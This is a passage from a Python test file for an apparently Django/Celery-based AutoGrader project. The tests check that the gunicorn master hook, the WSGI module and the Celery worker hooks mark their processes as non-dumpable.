            self.dumpable_after("import AutoGrader.celery"), ["dumpable 0"]
        )

    def test_the_gunicorn_master_hook_sets_it(self):
        self.assertEqual(
            self.dumpable_after(
                "import runpy\n"
                "hooks = runpy.run_path('gunicorn.conf.py')\n"
                "hooks['on_starting'](None)"
            ),
            ["dumpable 0"],
        )

    def test_the_wsgi_module_calls_it(self):
        source = (REPO / "AutoGrader" / "wsgi.py").read_text()
        self.assertIn("make_non_dumpable()", source)

    def test_the_prefork_worker_hook_calls_it(self):
        from celery.signals import worker_process_init

        from AutoGrader import celery_signals

        receivers = [
            ref() if isinstance(ref, weakref.ReferenceType) else ref
            for _, ref in worker_process_init.receivers  # type: ignore[attr-defined]
        ]
        self.assertIn(celery_signals.make_worker_process_non_dumpable, receivers)
